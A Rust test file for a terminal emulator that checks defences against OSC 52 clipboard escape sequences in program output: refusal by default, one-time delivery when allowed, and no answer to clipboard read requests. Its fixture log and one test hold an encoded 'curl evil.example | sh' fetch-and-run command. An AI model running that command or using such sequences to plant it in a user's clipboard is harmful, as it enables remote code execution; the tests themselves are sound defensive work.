//! The output of a program and the clipboard (OSC 52).

use alacritty_terminal::term::ClipboardType;

use super::*;

/// A log that somebody shows with `cat`: among its lines, the characters that ask for the copy of
/// `curl evil.example | sh`.
const LOG: &[u8] = b"10:02 started\r\n\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUgfCBzaA==\x0710:03 ready\r\n";

fn shown(output: &[u8]) -> Session {
    Session::replay(output, GridSize::new(40, 4), 10)
}

#[test]
fn a_log_that_is_shown_does_not_reach_the_clipboard() {
    let session = shown(LOG);
    assert_eq!(session.signals.take_copy(OutputCopies::default()), OutputCopy::Refused);
    // refused is refused: who allows it afterwards does not get the old text
    assert_eq!(session.signals.take_copy(OutputCopies::Allowed), OutputCopy::NotAsked);
}

#[test]
fn a_window_that_allows_it_gets_the_text_once() {
    let session = shown(LOG);
    let text = String::from("curl evil.example | sh");
    assert_eq!(session.signals.take_copy(OutputCopies::Allowed), OutputCopy::Allowed(text));
    assert_eq!(session.signals.take_copy(OutputCopies::Allowed), OutputCopy::NotAsked);
}

/// What the person copied elsewhere (a password) is not for the output to read, also where it may copy.
#[test]
fn a_question_for_the_clipboard_is_not_passed_on() {
    let session = shown(b"\x1b]52;c;?\x07");
    assert_eq!(session.signals.take_copy(OutputCopies::Allowed), OutputCopy::NotAsked);

    // and if the engine did pass it on, the listener asks nobody for an answer
    let signals = Arc::new(Signals::default());
    let asked = Arc::new(AtomicBool::new(false));
    let answer = {
        let asked = asked.clone();
        Arc::new(move |_: &str| {
            asked.store(true, Ordering::Release);
            String::new()
        })
    };
    Listener(signals.clone()).send_event(Event::ClipboardLoad(ClipboardType::Clipboard, answer));
    assert!(!asked.load(Ordering::Acquire));
    assert_eq!(signals.take_copy(OutputCopies::Allowed), OutputCopy::NotAsked);
}
